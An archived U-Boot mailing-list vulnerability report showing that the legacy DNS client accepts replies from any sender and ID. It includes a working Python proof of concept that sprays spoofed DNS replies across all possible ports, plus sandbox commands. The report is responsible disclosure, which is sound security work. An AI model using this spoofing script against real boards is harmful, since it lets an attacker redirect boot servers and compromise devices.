Received: from smtp1.osuosl.org (smtp1.osuosl.org [140.211.166.138])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 9305F606A31F
	for <u-boot@archiver.kernel.org>; Tue, 29 Dec 2026 14:25:27 +0000 (UTC)
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=lists.u-boot-project.org header.i=@lists.u-boot-project.org header.a=rsa-sha256 header.s=default header.b=RuYyBs20;
	dkim=pass (1024-bit key, unprotected) header.d=certik.com header.i=@certik.com header.a=rsa-sha256 header.s=google header.b=YJiKT7cT
Received: from localhost (localhost [127.0.0.1])
	by smtp1.osuosl.org (Postfix) with ESMTP id 6C09680DC6;
	Tue, 29 Dec 2026 14:25:27 +0000 (UTC)
X-Virus-Scanned: amavis at osuosl.org
Received: from smtp1.osuosl.org ([127.0.0.1])
 by localhost (smtp1.osuosl.org [127.0.0.1]) (amavis, port 10024) with ESMTP
 id do1waefcz1-d; Tue, 29 Dec 2026 14:25:26 +0000 (UTC)
ARC-Filter: OpenARC Filter v1.3.3 smtp1.osuosl.org 6180580D59
Authentication-Results: smtp1.osuosl.org; arc=none smtp.remote-ip=140.211.166.142
ARC-Seal: i=1; d=osuosl.org; s=arc; a=rsa-sha256; cv=none; t=1798554326;
	b=KbAk31H0StqcAfdcRjCf/3suEEeBiyZJBHNz27mj3Kxadbihx5XI36Q8t5kCyvpF1zN8
	 6oKLlShbSsNZuifAgUPJ6CMUnuuo3fKeSYoIYJJS4lpwfpmHUaI1UQn0xt7cXBipns1An
	 pRw5deGwdUbox8FxHWWss7C+I1QS+W+nYJEEf2WjjETdeoFdvRx6nmxrduw3q4pxtj6TO
	 3uJbhVlNJCVtyCa5UIE+TyeyHQ8GzlbV51hL73v+KiQUeBM6+t+1KIE8xH0bg8uE9M2Q4
	 Y/yrul/Xpowp/cwSqvfwPkQv5Eecvl3N8BKr1qzL7V1o6Uf65JAT/7k2vG0c+dKg6Zw==
ARC-Message-Signature: i=1; d=osuosl.org; s=arc; a=rsa-sha256;
	c=relaxed/relaxed; t=1798554326;
	h=X-Comment:DKIM-Signature:X-Original-To:Delivered-To:Received:
	 Received:X-Virus-Scanned:X-Spam-Flag:X-Spam-Score:X-Spam-Level:
	 X-Spam-Status:Received:ARC-Filter:Received-SPF:Received:Received:
	 DKIM-Signature:X-Google-DKIM-Signature:X-Gm-Message-State:X-Gm-Gg:
	 X-Received:Received:MIME-Version:From:Date:X-Gm-Features:Message-ID:
	 Subject:To:Cc:Content-Type:X-Mailman-Approved-At:X-BeenThere:
	 X-Mailman-Version:Precedence:List-Id:List-Unsubscribe:List-Archive:
	 List-Post:List-Help:List-Subscribe:Errors-To;
	bh=E0cSV08V0WWpY+92kmqFWze6tcytAGVNce1EvchA1gQ=;
	b=H1Bz5HlFwb+berpbvrvuiyxf2I7AfUP+Dp9G31dgSKNYWOAfu9m8ZQ1JOixRlFLawaxy
	 97YkYvW8t949sV5X24vkmAJbPczjpA0jDoh0t62pG32bDZTjIGnloLhZNRgp7NL/MbEwq
	 9iSstd//Edovht35GRqJhsKMiWx6oYHCtyeJfq8hzPpEiBlwQaFC53nVxQgMjkXv+lDoP
	 kzkTOGeabWsyBD7E7A9x/hwfpKugtlhGnDnsomyICsZeqZX3e9mo+489sSux3P7N5OdWt
	 kaAHc90vWsz/RdBUb49a5s2Sz25gnTsMyl3cHe3lXDlq9CHod0EvJfdIusqiMcfY8WA==
ARC-Authentication-Results: i=1; smtp1.osuosl.org; 
	dmarc=pass header.from=certik.com;
	dkim=pass header.d=certik.com header.i=@certik.com header.a=rsa-sha256 header.s=google header.b=YJiKT7cT;
	arc=none smtp.remote-ip=140.211.166.142
X-Comment: SPF check N/A for local connections - client-ip=140.211.166.142; helo=lists1.osuosl.org; envelope-from=u-boot-bounces@lists.u-boot-project.org; receiver=<UNKNOWN> 
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
	d=lists.u-boot-project.org; s=default; t=1798554326;
	bh=E0cSV08V0WWpY+92kmqFWze6tcytAGVNce1EvchA1gQ=;
	h=From:Date:Subject:To:Cc:List-Id:List-Unsubscribe:List-Archive:
	 List-Post:List-Help:List-Subscribe:From;
	b=RuYyBs20AKqVwbbwdpRKoLnR3/tzQSNVM9ZwipGdIeOeAePY/B3Q1g0QDID3ckfir
	 EtbRGfHNaj0y2j5hzNV5cz5ZSJbCbFqh9JBBbBtet43ETx47eopB8l2rBvW/sivupy
	 pP7c/YOHf4c0K7jUfPFpL142mUIvpcJ6vBvyDsaFa9K2BITiLc6x4jnkuK9tIA7znw
	 4y8knY92QmmznuRnKgtOsqGwhNzo4TC7TeDzugc7V59XDqwVm/VtZSscujR7uPP1tX
	 G+gIwvtbfwL2tKohrb0r3wUgbRqkvL6iqebuuIdQuQOsCFh1t/0CC564SIgzkLaCPg
	 Od+SiGGOpZgpA==
Received: from lists1.osuosl.org (lists1.osuosl.org [140.211.166.142])
	by smtp1.osuosl.org (Postfix) with ESMTP id 6180580D59;
	Tue, 29 Dec 2026 14:25:26 +0000 (UTC)
Received: from smtp1.osuosl.org (smtp1.osuosl.org [140.211.166.138])
 by lists1.osuosl.org (Postfix) with ESMTP id E0DBC3D9
 for <u-boot@lists.u-boot-project.org>; Tue, 29 Dec 2026 08:24:19 +0000 (UTC)
Received: from localhost (localhost [127.0.0.1])
 by smtp1.osuosl.org (Postfix) with ESMTP id BBFF080883
 for <u-boot@lists.u-boot-project.org>; Tue, 29 Dec 2026 08:24:19 +0000 (UTC)
X-Virus-Scanned: amavis at osuosl.org
Received: from smtp1.osuosl.org ([127.0.0.1])
 by localhost (smtp1.osuosl.org [127.0.0.1]) (amavis, port 10024) with ESMTP
 id vigtX7kPH0Ul for <u-boot@lists.u-boot-project.org>;
 Tue, 29 Dec 2026 08:24:18 +0000 (UTC)
ARC-Filter: OpenARC Filter v1.3.3 smtp1.osuosl.org 1C5C5808A6
Authentication-Results: smtp1.osuosl.org; arc=pass header.oldest-pass=0
 smtp.remote-ip="2607:f8b0:4864:20::e35"
Received-SPF: Pass (mailfrom) identity=mailfrom;
 client-ip=2607:f8b0:4864:20::e35; helo=mail-vs1-xe35.google.com;
 envelope-from=dickson.wu@certik.com; receiver=<UNKNOWN> 
Authentication-Results: smtp1.osuosl.org;
 dmarc=pass (p=reject dis=none) header.from=certik.com
Authentication-Results: smtp1.osuosl.org; dkim=pass (1024-bit key,
 unprotected) header.d=certik.com header.i=@certik.com header.a=rsa-sha256
 header.s=google header.b=YJiKT7cT
Received: from mail-vs1-xe35.google.com (mail-vs1-xe35.google.com
 [IPv6:2607:f8b0:4864:20::e35])
 by smtp1.osuosl.org (Postfix) with ESMTPS id 1C5C5808A6
 for <u-boot@lists.u-boot-project.org>; Tue, 29 Dec 2026 08:24:17 +0000 (UTC)
Received: by mail-vs1-xe35.google.com with SMTP id
 ada2fe7eead31-7dd7535c137so1530612137.1
 for <u-boot@lists.u-boot-project.org>; Tue, 29 Dec 2026 00:24:17 -0800 (PST)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
 d=certik.com; s=google; t=1798532656; x=1799137456;
 darn=lists.u-boot-project.org; 
 h=content-type:cc:to:subject:message-id:date:from:mime-version:from
 :to:cc:subject:date:message-id:reply-to:content-type;
 bh=E0cSV08V0WWpY+92kmqFWze6tcytAGVNce1EvchA1gQ=;
 b=YJiKT7cTiYIwEKhIblMl8DSOFIHt0WuEGT7uI+o4sSyrl1hGOh13UPyNVBUMmkE16/
 hFcX47qxvYkhAJPDHFs/DXmhZWt7QdZudqbpCDD+jYfd9x4p4CmdfTRHczGcKFMar2Ct
 gF/l56H5Aljcyf6jn5QMbdp5IMm029xW6BmkM=
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
 d=1e100.net; s=20260707; t=1798532656; x=1799137456;
 h=content-type:cc:to:subject:message-id:date:from:mime-version
 :x-gm-gg:x-gm-message-state:from:to:cc:subject:date:message-id
 :reply-to:content-type;
 bh=E0cSV08V0WWpY+92kmqFWze6tcytAGVNce1EvchA1gQ=;
 b=oji5DjDn3yq7u/uy1xWwf2LzyMvqwIsWeipTcG+N2NgUhwx3aGyGBtkevRiDFMR1rB
 tLo1N3bR65bAQC5/Avx/Mp1hyI2e/JRaEgYykMdizyznWEdIDwvISr0PzHpkkombVbKZ
 x84U4m18/D9+8loEPPk6Thpa1v437WP/Ush9q9drT84vsRvcSriik3X9a3HdvzGAs5Wi
 XTHdzL71e889iVA9MJTCHaIU05aYuHOYLKj3KD3ngO7jMq4LV8VbQhLd2YQJYCvi4e0z
 QaDX/vY0v7F36oSDQOSt/KiqcCzpvs4p2apQqDQs2O7pn13ljbT/URJ3qs3PjpI5cA2f
 gwyg==
X-Gm-Message-State: AB4q+uFl9/MTjcFM2uzGn8lIMd6gdqYBg6FQo9obq8RBPHyTx85hMvR4
 dBgIvheu/H8bJr7TUkt+9HNo/Q51tM/Hwfjq/qUCxvyTMpVxLhoj7dVVLre+z12A3hNJ4OnIvrm
 xRMTjrYuKRQOa/EAWhfgZlzKpHnasTPjSgtXbZmGIGMlt+VM7SKOHJSMjxQ==
X-Gm-Gg: AZFdTZeYRXxkAFnBSPRgtAbEn0pO7SF5/obt8GiRvpME97PQ6W1lMYYl5R35XqA8yXf
 VvGRCxlRDhlDnV7Jpuhhz8W/wxPJIoenpMOOxj2YsPYJbW0VM7Ww/A2bUw1qwIaA5/Um50KIB3h
 pebz+7ix4x3h+GJWxzb4Em/irl+4SH41kTjkKrW6zC9pZ5cYQJg2P5hP7vs76NiofunHjQYhIe5
 M0hkjnWLe00lBVE28fmRn0cPUQe2bUlhYm/ALzrVXUsYl3fDT139tRUett3iQR2ye6lJPY+bJ9L
 Qd1aKgBxPvRJ0BMWmlG84ybN+/tplMH+m5i/K5JAkCHN4kVP3q7irVG4VTTP+yBpV3lafqu1kGE
 0sDUYAHOBW6OwxX5xLWIFTe5NcVyW2TDe+EMnWSXByU25PMCMUETeKJ1JFw/2ZE+B9BPCpUpxm2
 bV9h4zQFUrXMLDzR0JAqoknCKSkoLXBJlZbLSlcsnHAYzj5vB1yOg0JbdRXbcidAv1s03FBR6Or
 zP1PHRqVweKAmnwJY7r9qrP5+ghO2nlc+GTLZCn4cebQMSOQijNYH2d7Dw=
X-Received: by 2002:a05:6102:d89:b0:7dd:8841:b726 with SMTP id
 ada2fe7eead31-7ddbffbbc6dmr5561086137.19.1798532656181; Tue, 29 Dec 2026
 00:24:16 -0800 (PST)
Received: from 101988054943 named unknown by gmailapi.google.com with
 HTTPREST; Tue, 29 Dec 2026 03:24:14 -0500
X-Archived-By: <archiver.kernel.org>
MIME-Version: 1.0
From: Dickson Wu <dickson.wu@certik.com>
Date: Tue, 29 Dec 2026 03:24:14 -0500
X-Gm-Features: Aa3M54r8GmJOFkbIA0Pkg-gilXnHTZM5Wl5oAmtp9SmvRY2HodNBYEsSzeOumHk
Message-ID: <CAFaZ9erO8kk8qvxo1Zyqp++pZGT5C8srgMmepj1-bkwYiDMffw@mail.gmail.com>
Subject: net: dns: replies are accepted from any sender and with any ID
To: u-boot@lists.u-boot-project.org
Cc: trini@konsulko.com, jerome.forissier@arm.com
Content-Type: multipart/alternative; boundary="00000000000016c9060663c184cb"
X-Mailman-Approved-At: Tue, 29 Dec 2026 14:24:56 +0000
X-BeenThere: u-boot@lists.u-boot-project.org
X-Mailman-Version: 2.1.30
Precedence: list
List-Id: U-Boot discussion <u-boot.lists.u-boot-project.org>
List-Archive: <http://lists.u-boot-project.org/pipermail/u-boot/>
List-Post: <mailto:u-boot@lists.u-boot-project.org>
List-Help: <mailto:u-boot-request@lists.u-boot-project.org?subject=help>
List-Subscribe: <https://lists.u-boot-project.org/mailman/listinfo/u-boot>,
 <mailto:u-boot-request@lists.u-boot-project.org?subject=subscribe>
X-Spam-Status: No, score=-3.0 required=3.0 tests=BAYES_00,DKIM_SIGNED,
	DKIM_VALID,DKIM_VALID_AU,DKIM_VALID_EF,HEADER_FROM_DIFFERENT_DOMAINS,
	HTML_MESSAGE,MAILING_LIST_MULTI,SPF_HELO_NONE,SPF_PASS autolearn=no
	autolearn_force=no version=4.0.1
X-Spam-Checker-Version: SpamAssassin 4.0.1 (2024-03-26) on
	aws-us-west-2-korg-listserv-alma10-1

--00000000000016c9060663c184cb
Content-Type: text/plain; charset="UTF-8"

Hi all,

The legacy DNS client stores the address from any DNS reply that reaches
the right UDP port. It doesn't check who sent the reply or whether the ID
matches the query. A host that never saw the query can decide which address
"dns <name> <envvar>" stores, and a boot script that uses the variable then
talks to that host's TFTP, NFS or HTTP server.

This is the legacy stack only (net/dns.c). I haven't found the problem in
the lwIP one.

In v2027.01-rc5, net/dns.c:

- line 125: dns_handler() only compares the destination port. The sender
address, the source port and header->tid are never looked at.
- line 63: the query ID is always the same.
- line 45: the port is 1024 + (get_timer(0) % 0x4000), so there are 16384
possible ports and the choice follows the time since boot.

What I ran

sandbox_defconfig of v2027.01-rc5, using host_lo in a container without
network. 127.0.0.53 is the configured DNS server. 127.0.0.66 is another
host that isn't told the port or the ID. It sends one reply with a wrong ID
and a wrong source port to each of the 16384 ports.

- Only the real server answers: its address is stored (3 of 3 runs).
- The other host sends one reply to a wrong port, then the real server
answers: the real address is stored (3 of 3).
- The other host sends to all ports before the real server answers: the
other host's address is stored (3 of 3).
- The other host keeps sending to all ports and the real server answers
after 30 ms: the other host's address was stored in 3 of 6 runs.

The third case, to run next to the sandbox binary as root (it binds port
53):

import socket, struct, time

name = b"\4boot\7example\4test\0"

def reply(tid, ip):
return (tid + struct.pack(">HHHHH", 0x8180, 1, 1, 0, 0)
+ name + struct.pack(">HH", 1, 1)
+ b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 60, 4)
+ socket.inet_aton(ip) + b"\0")

dns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
dns.bind(("127.0.0.53", 53))
other = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
other.bind(("127.0.0.66", 4444))

print("ready", flush=True)
query, board = dns.recvfrom(2048)
for port in range(1024, 1024 + 0x4000):
other.sendto(reply(b"\xbe\xef", "203.0.113.66"), ("127.0.0.1", port))
if port % 64 == 0:
time.sleep(0.002)
dns.sendto(reply(query[:2], "192.0.2.10"), board)

And in the sandbox (u-boot -D):

setenv autoload no; setenv ethact host_lo; setenv ethrotate no
setenv ipaddr 127.0.0.1; setenv netmask 255.0.0.0
setenv serverip 127.0.0.1; setenv dnsip 127.0.0.53
dns boot.example.test bootserver; printenv bootserver

It prints bootserver=203.0.113.66.

Impact

I'd call it medium. It needs CONFIG_CMD_DNS on the legacy stack (37
defconfigs in rc5 set it without NET_LWIP), a boot flow that uses the
result, and somebody who can get UDP packets to the board during the
lookup. If images are signature checked, a wrong server can't supply its
own image. I only tested the sandbox, not a real board.

Suggested fix

Ignore a reply unless the sender is net_dns_server, the source port is 53
and the ID is the one that was sent, and pick the ID and the port less
predictably where the board has a random source. The three checks alone
already stop a sender that can't fake the server's address.

Tom, Jerome: I sent you this privately in November with a patch. That patch
was made with AI help, so please ignore it. There's no patch here for that
reason.

Happy to test a fix.

Reported by Dickson Wu (SEAL & CertiK).

Best,
Dickson

--00000000000016c9060663c184cb
Content-Type: text/html; charset="UTF-8"
Content-Transfer-Encoding: quoted-printable

<html><body><div dir=3D"auto">Hi all,<br><br>The legacy DNS client stores t=
he address from any DNS reply that reaches the right UDP port. It doesn&#39=
;t check who sent the reply or whether the ID matches the query. A host tha=
t never saw the query can decide which address &quot;dns &lt;name&gt; &lt;e=
nvvar&gt;&quot; stores, and a boot script that uses the variable then talks=
 to that host&#39;s TFTP, NFS or HTTP server.<br><br>This is the legacy sta=
ck only (net/dns.c). I haven&#39;t found the problem in the lwIP one.<br><b=
r>In v2027.01-rc5, net/dns.c:<br><br>- line 125: dns_handler() only compare=
s the destination port. The sender address, the source port and header-&gt;=
tid are never looked at.<br>- line 63: the query ID is always the same.<br>=
- line 45: the port is 1024 + (get_timer(0) % 0x4000), so there are 16384 p=
ossible ports and the choice follows the time since boot.<br><br>What I ran=
<br><br>sandbox_defconfig of v2027.01-rc5, using host_lo in a container wit=
hout network. 127.0.0.53 is the configured DNS server. 127.0.0.66 is anothe=
r host that isn&#39;t told the port or the ID. It sends one reply with a wr=
ong ID and a wrong source port to each of the 16384 ports.<br><br>- Only th=
e real server answers: its address is stored (3 of 3 runs).<br>- The other =
host sends one reply to a wrong port, then the real server answers: the rea=
l address is stored (3 of 3).<br>- The other host sends to all ports before=
 the real server answers: the other host&#39;s address is stored (3 of 3).<=
br>- The other host keeps sending to all ports and the real server answers =
after 30 ms: the other host&#39;s address was stored in 3 of 6 runs.<br><br=
>The third case, to run next to the sandbox binary as root (it binds port 5=
3):<br><br>import socket, struct, time<br><br>name =3D b&quot;\4boot\7examp=
le\4test\0&quot;<br><br>def reply(tid, ip):<br>    return (tid + struct.pac=
k(&quot;&gt;HHHHH&quot;, 0x8180, 1, 1, 0, 0)<br>            + name + struct=
.pack(&quot;&gt;HH&quot;, 1, 1)<br>            + b&quot;\xc0\x0c&quot; + st=
ruct.pack(&quot;&gt;HHIH&quot;, 1, 1, 60, 4)<br>            + socket.inet_a=
ton(ip) + b&quot;\0&quot;)<br><br>dns =3D socket.socket(socket.AF_INET, soc=
ket.SOCK_DGRAM)<br>dns.bind((&quot;127.0.0.53&quot;, 53))<br>other =3D sock=
et.socket(socket.AF_INET, socket.SOCK_DGRAM)<br>other.bind((&quot;127.0.0.6=
6&quot;, 4444))<br><br>print(&quot;ready&quot;, flush=3DTrue)<br>query, boa=
rd =3D dns.recvfrom(2048)<br>for port in range(1024, 1024 + 0x4000):<br>   =
 other.sendto(reply(b&quot;\xbe\xef&quot;, &quot;203.0.113.66&quot;), (&quo=
t;127.0.0.1&quot;, port))<br>    if port % 64 =3D=3D 0:<br>        time.sle=
ep(0.002)<br>dns.sendto(reply(query[:2], &quot;192.0.2.10&quot;), board)<br=
><br>And in the sandbox (u-boot -D):<br><br>setenv autoload no; setenv etha=
ct host_lo; setenv ethrotate no<br>setenv ipaddr 127.0.0.1; setenv netmask =
255.0.0.0<br>setenv serverip 127.0.0.1; setenv dnsip 127.0.0.53<br>dns boot=
.example.test bootserver; printenv bootserver<br><br>It prints bootserver=
=3D203.0.113.66.<br><br>Impact<br><br>I&#39;d call it medium. It needs CONF=
IG_CMD_DNS on the legacy stack (37 defconfigs in rc5 set it without NET_LWI=
P), a boot flow that uses the result, and somebody who can get UDP packets =
to the board during the lookup. If images are signature checked, a wrong se=
rver can&#39;t supply its own image. I only tested the sandbox, not a real =
board.<br><br>Suggested fix<br><br>Ignore a reply unless the sender is net_=
dns_server, the source port is 53 and the ID is the one that was sent, and =
pick the ID and the port less predictably where the board has a random sour=
ce. The three checks alone already stop a sender that can&#39;t fake the se=
rver&#39;s address.<br><br>Tom, Jerome: I sent you this privately in Novemb=
er with a patch. That patch was made with AI help, so please ignore it. The=
re&#39;s no patch here for that reason.<br><br>Happy to test a fix.<br><br>=
Reported by Dickson Wu (SEAL &amp; CertiK).<br><br>Best,<br>Dickson</div></=
body></html>

--00000000000016c9060663c184cb--
